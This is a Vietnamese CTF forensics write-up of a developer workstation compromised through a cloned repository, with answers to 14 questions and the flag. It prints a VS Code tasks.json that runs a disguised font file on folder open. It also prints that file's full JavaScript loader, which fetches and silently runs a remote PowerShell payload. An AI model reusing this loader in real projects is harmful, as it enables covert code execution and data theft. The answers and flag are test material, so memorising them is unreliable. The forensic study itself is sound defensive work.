# Zero Hour
## Đề bài
A developer's workstation has been compromised following routine development activity. Examine the provided evidence to uncover exactly what occurred on the system.

## Giải
Sau khi tải về thì được ảnh đĩa `Zero Hour.E01`. Thực hiện kết nối đến server và trả lời câu hỏi

### Q1) What is the filename of the artifact responsible for initiating the compromise?
*Format: Filename.ext*

Đầu tiên cần xác định vector tấn công. Mình bắt đầu bằng việc kiểm tra lịch sử duyệt web `Edge` của người dùng. Trích xuất `Users/kimsh/AppData/Local/Microsoft/Edge/User Data/Default/History` là lịch sử duyệt web, thấy người dùng đã truy cập đến repo `atlas` từ github. Lịch sử Powershell `Users/kimsh/AppData/Roaming/Microsoft/Windows/Powershell/PSReadline/ConsoleHost_history.txt` cho thấy người dùng đã clone repo này về
![image](img1.png)
![image](img2.png)

Điều tra repo này tại thư mục `Users/kimsh/Documents/Projects/atlas`. Trong thư mục `.vscode` có file `tasks.json` vốn để tự động thực hóa các tác vụ, ở đây là build và thực thi file font `inter.woff2` bằng nodejs ngay khi thư mục được mở. Điều này đáng chú ý vì file font lại được yêu cầu chạy như code javascript một cách tự động.
``` json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "Build",
      "type": "shell",
      "command": "node",
      "args": [
        "${workspaceFolder}/assets/fonts/inter.woff2"
      ],
      "problemMatcher": [],
      "group": {
        "kind": "build",
        "isDefault": true
      },
      "presentation": {
        "reveal": "always",
        "panel": "dedicated",
        "focus": false,
        "clear": true,
        "showReuseMessage": false
      },
      "runOptions": {
        "runOn": "folderOpen"
      }
    }
  ]
}
```
**Answer: inter.woff2**

### Q2) What is the complete URL used by inter.woff2 to retrieve the next stage payload?

Phân tích file `inter.woff2` cho thấy bên trong file này thực chất là code javascript thực hiện kết nối mạng và tải xuống file `Serv1ce.ps1` và chạy nó bằng Powershell với cờ `Hidden`
``` javascript
const http = require("http");
const fs = require("fs");
const path = require("path");
const os = require("os");
const { execFile } = require("child_process");

const url = "http://172.31.57.172:8000/Serv1ce.ps1";
const destination = path.join(os.tmpdir(), "Serv1ce.ps1");

http.get(url, (response) => {
    if (response.statusCode !== 200) { response.resume(); process.exitCode = 1; return; }

    const file = fs.createWriteStream(destination);
    response.pipe(file);

    file.on("finish", () => {
        file.close(() => {
            const shell = process.platform === "win32" ? "powershell.exe" : "pwsh";
            execFile(
                shell,
                ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", destination],
                { timeout: 20000, windowsHide: true },
                (error, stdout, stderr) => {
                    if (stdout) process.stdout.write(stdout);
                    if (stderr) process.stderr.write(stderr);
                    setTimeout(() => { try { fs.unlinkSync(destination); } catch (_) {} }, 3000);
                }
            );
        });
    });
    file.on("error", () => { process.exitCode = 1; });
}).on("error", () => { process.exitCode = 1; });
```

**Answer: http://172.31.57.172:8000/Serv1ce.ps1**

### Q3) What is the filename of the primary malicious executable introduced onto the compromised workstation?
*Format: Filename.ext*

Trích xuất log `Security.evtx` từ `Windows/System32/winevt/Logs` và phân tích bằng EvtxEcmd và Timeline Explorer. Tìm kiếm từ khóa `Serv1ce.ps1` thì thấy Record 13507 với EventID 4688 (Tiến trình được khởi tạo) ghi lại `Serv1ce.ps1` được chạy với PID `0x4C4`.
```json
{"EventData":{"Data":[{"@Name":"SubjectUserSid","#text":"S-1-5-21-1142805141-437418977-4177119056-1001"},{"@Name":"SubjectUserName","#text":"kimsh"},{"@Name":"SubjectDomainName","#text":"DESKTOP-DUAAKG6"},{"@Name":"SubjectLogonId","#text":"0x454BC"},{"@Name":"NewProcessId","#text":"0x4C4"},{"@Name":"NewProcessName","#text":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},{"@Name":"TokenElevationType","#text":"%%1938"},{"@Name":"ProcessId","#text":"0xD94"},{"@Name":"CommandLine","#text":"powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\Users\\kimsh\\AppData\\Local\\Temp\\Serv1ce.ps1"},{"@Name":"TargetUserSid","#text":"S-1-0-0"},{"@Name":"TargetUserName","#text":"-"},{"@Name":"TargetDomainName","#text":"-"},{"@Name":"TargetLogonId","#text":"0x0"},{"@Name":"ParentProcessName","#text":"C:\\Program Files\\nodejs\\node.exe"},{"@Name":"MandatoryLabel","#text":"S-1-16-8192"}]}}
```
Tìm tiến trình có parent PID là `0x4C4` thì record 13610 ghi lại tiến trình `0x135C` có tiến trình cha là `0x4C4` được khởi tạo với tên `WindowsUpdate.exe`
``` json
{"EventData":{"Data":[{"@Name":"SubjectUserSid","#text":"S-1-5-21-1142805141-437418977-4177119056-1001"},{"@Name":"SubjectUserName","#text":"kimsh"},{"@Name":"SubjectDomainName","#text":"DESKTOP-DUAAKG6"},{"@Name":"SubjectLogonId","#text":"0x454BC"},{"@Name":"NewProcessId","#text":"0x135C"},{"@Name":"NewProcessName","#text":"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WindowsUpdate.exe"},{"@Name":"TokenElevationType","#text":"%%1938"},{"@Name":"ProcessId","#text":"0x4C4"},{"@Name":"CommandLine","#text":"\"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WindowsUpdate.exe\" /quiet "},{"@Name":"TargetUserSid","#text":"S-1-0-0"},{"@Name":"TargetUserName","#text":"-"},{"@Name":"TargetDomainName","#text":"-"},{"@Name":"TargetLogonId","#text":"0x0"},{"@Name":"ParentProcessName","#text":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},{"@Name":"MandatoryLabel","#text":"S-1-16-8192"}]}}
```

**Answer: WindowsUpdate.exe**

### Q4) When was the primary malicious executable first executed (UTC)?
*Format: DD-MM-YYYY HH:MM:SS*

Trích xuất thư mục `Windows\Prefetch` và phân tích bằng PECmd và TimelineExplorer thì thấy file được chạy 1 lần vào thời điểm `2026-12-04 13:20:17`

![image](img3.png)

**Answer: 04-12-2026 13:20:17**

### Q5) When was persistence first established (UTC) and which user account was affected?
*Format: DD-MM-YYYY HH:MM:SS_username*

Tiếp tục với `Security.evtx` tìm các tiến trình có tiến trình cha là `0x135C` thì thấy record 18888 cho thấy tiến trình được copy đến thư mục Startup của user `kimsh`
```json
{"EventData":{"Data":[{"@Name":"SubjectUserSid","#text":"S-1-5-21-1142805141-437418977-4177119056-1001"},{"@Name":"SubjectUserName","#text":"kimsh"},{"@Name":"SubjectDomainName","#text":"DESKTOP-DUAAKG6"},{"@Name":"SubjectLogonId","#text":"0x52EA6"},{"@Name":"NewProcessId","#text":"0x948"},{"@Name":"NewProcessName","#text":"C:\\Users\\kimsh\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\WindowsUpdate.exe"},{"@Name":"TokenElevationType","#text":"%%1938"},{"@Name":"ProcessId","#text":"0x119C"},{"@Name":"CommandLine","#text":"\"C:\\Users\\kimsh\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\WindowsUpdate.exe\" "},{"@Name":"TargetUserSid","#text":"S-1-0-0"},{"@Name":"TargetUserName","#text":"-"},{"@Name":"TargetDomainName","#text":"-"},{"@Name":"TargetLogonId","#text":"0x0"},{"@Name":"ParentProcessName","#text":"C:\\Windows\\explorer.exe"},{"@Name":"MandatoryLabel","#text":"S-1-16-8192"}]}}
```

Trích xuất `$MFT` và phân tích bằng MFTECmd và TimelineExplorer thì thấy bản copy được tạo tại thời điểm `2026-12-04 13:20:17`

![image](img4.png)

**Answer: 04-12-2026 13:20:17_kimsh**

Câu này còn có cách tiếp cận bằng cách trích xuất file `WindowsUpdate.exe` từ `\Users\kimsh\AppData\Local\Temp\WindowsUpdate.exe` và thực hiện dịch ngược bằng ida. Chương trình được viết bằng C, hàm `install_persistence` cho thấy nó thực hiện tự copy sang thư mục  `C:\\Users\\kimsh\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\WindowsUpdate.exe` và sửa registry key trỏ đến nó

![image](img5.png)

### Q6) What is the IP address and port of the primary c2 server?
*Format: ip:port*

Log `Security.evtx` ghi nhận việc tạo kết nối bởi mã độc với EventID 4956 trong record 113612 kết nối đến ip `172.31.57.172` port `8080`
```json
{"EventData":{"Data":[{"@Name":"ProcessID","#text":"4956"},{"@Name":"Application","#text":"\\device\\harddiskvolume2\\users\\kimsh\\appdata\\local\\temp\\windowsupdate.exe"},{"@Name":"Direction","#text":"%%14593"},{"@Name":"SourceAddress","#text":"10.0.2.15"},{"@Name":"SourcePort","#text":"49805"},{"@Name":"DestAddress","#text":"172.31.57.172"},{"@Name":"DestPort","#text":"8080"},{"@Name":"Protocol","#text":"6"},{"@Name":"FilterRTID","#text":"67539"},{"@Name":"LayerName","#text":"%%14611"},{"@Name":"LayerRTID","#text":"48"},{"@Name":"RemoteUserID","#text":"S-1-0-0"},{"@Name":"RemoteMachineID","#text":"S-1-0-0"}]}}
```
**Answer: 172.31.57.172:8080**

Câu này nếu dịch ngược thì hàm `connect_to_c2` có hardcode ip `172.31.57.172` cùng với port ở dạng hex `0x1f90` (8080)

![image](img6.png)

### Q7) What is the encryption key used for C2 communication?
*Format: Complete encryption key (case-sensitive)*
Hàm `init_crypto` hardcode key

![image](img7.png)

**Answer: BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA**

### Q8) What system commands were executed by the attacker, in chronological order?
*Format: command1,command2,command3,..*

Log `Security.evtx` ghi lại các lệnh đã được chạy bởi kẻ tấn công và ghi kết quả vào `cmd_out.txt`

![image](img8.png)
**Answer: whoami,ipconfig,dir,netstat**

### Q9) Provide the absolute path of the file used to store the results of the attacker’s system reconnaissance.
*Format: C:\Folder\Subfolder\Filename.ext*

**Answer: C:\temp\cmd_out.txt**

### Q10) When was the secondary malicious executable first executed (UTC)?
*Format: DD-MM-YYYY HH:MM:SS*

Tiến trình cha `0x135C` sinh ra tiến trình con `0x23A0` có file thực thi `WarFault.exe` được ghi lại tại record 13636
```json
{"EventData":{"Data":[{"@Name":"SubjectUserSid","#text":"S-1-5-21-1142805141-437418977-4177119056-1001"},{"@Name":"SubjectUserName","#text":"kimsh"},{"@Name":"SubjectDomainName","#text":"DESKTOP-DUAAKG6"},{"@Name":"SubjectLogonId","#text":"0x454BC"},{"@Name":"NewProcessId","#text":"0x23A0"},{"@Name":"NewProcessName","#text":"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WarFault.exe"},{"@Name":"TokenElevationType","#text":"%%1938"},{"@Name":"ProcessId","#text":"0x135C"},{"@Name":"CommandLine","#text":"\"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WarFault.exe\" "},{"@Name":"TargetUserSid","#text":"S-1-0-0"},{"@Name":"TargetUserName","#text":"-"},{"@Name":"TargetDomainName","#text":"-"},{"@Name":"TargetLogonId","#text":"0x0"},{"@Name":"ParentProcessName","#text":"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WindowsUpdate.exe"},{"@Name":"MandatoryLabel","#text":"S-1-16-8192"}]}}
```
Tìm file này trong Prefetch thì thấy file được thực thi 1 lần vào lúc `2026-12-04 13:20:54`

![image](img9.png)

**Answer: 04-12-2026 13:20:54**

Khi dịch ngược bằng ida, hàm `drop_and_run_infostealer` cho thấy file được tải xuống từ `http://172.31.57.172:8000/WarFault.exe`
![image](img10.png)

### Q11) What is the absolute filesystem path of the executable responsible for unauthorized data collection?
*Format: C:\Folder\Subfolder\Filename.ext*

**Answer: C:\Users\kimsh\AppData\Local\Temp\WarFault.exe**

### Q12) What is the full path of the file prepared for data exfiltration
*Format: C:\Folder\Subfolder\Filename.ext*

Tìm `WarFault.exe` trong log `Security`, có thể thấy câu lệnh thực hiện sử dụng 7-zip để nén dữ liệu thành `C:\Temp\data.zip` để rò rỉ dữ liệu trong record 13708
```json
{"EventData":{"Data":[{"@Name":"SubjectUserSid","#text":"S-1-5-21-1142805141-437418977-4177119056-1001"},{"@Name":"SubjectUserName","#text":"kimsh"},{"@Name":"SubjectDomainName","#text":"DESKTOP-DUAAKG6"},{"@Name":"SubjectLogonId","#text":"0x454BC"},{"@Name":"NewProcessId","#text":"0x2778"},{"@Name":"NewProcessName","#text":"C:\\Windows\\System32\\cmd.exe"},{"@Name":"TokenElevationType","#text":"%%1938"},{"@Name":"ProcessId","#text":"0x23A0"},{"@Name":"CommandLine","#text":"C:\\Windows\\system32\\cmd.exe /c powershell -command \"&amp; 'C:\\Program Files\\7-Zip\\7z.exe' a 'C:\\Temp\\data.zip' 'C:\\Temp\\browser_data'\""},{"@Name":"TargetUserSid","#text":"S-1-0-0"},{"@Name":"TargetUserName","#text":"-"},{"@Name":"TargetDomainName","#text":"-"},{"@Name":"TargetLogonId","#text":"0x0"},{"@Name":"ParentProcessName","#text":"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WarFault.exe"},{"@Name":"MandatoryLabel","#text":"S-1-16-8192"}]}}
```

**Answer: C:\Temp\data.zip**

### Q13) What is the destination IP address and port used for data exfiltration?
*Format: ip:port*

Ngay sau khi nén dữ liệu, chương trình thực hiện mở kết nối đến ip `192.168.1.42` port `5418` (record 13772)
```json
{"EventData":{"Data":[{"@Name":"ProcessID","#text":"9120"},{"@Name":"Application","#text":"\\device\\harddiskvolume2\\users\\kimsh\\appdata\\local\\temp\\warfault.exe"},{"@Name":"Direction","#text":"%%14593"},{"@Name":"SourceAddress","#text":"10.0.2.15"},{"@Name":"SourcePort","#text":"49820"},{"@Name":"DestAddress","#text":"192.168.1.42"},{"@Name":"DestPort","#text":"5418"},{"@Name":"Protocol","#text":"6"},{"@Name":"FilterRTID","#text":"67539"},{"@Name":"LayerName","#text":"%%14611"},{"@Name":"LayerRTID","#text":"48"},{"@Name":"RemoteUserID","#text":"S-1-0-0"},{"@Name":"RemoteMachineID","#text":"S-1-0-0"}]}}
```
**Answer:192.168.1.42:5418**

### Q14) How many unique malicious executables were executed during the compromise?
*Format: number of executable*

**Answer: 2**

**Flag: bi0sctf{1nv3st1gat110n_r3v3al3d_th3_truth_gg5_829471}**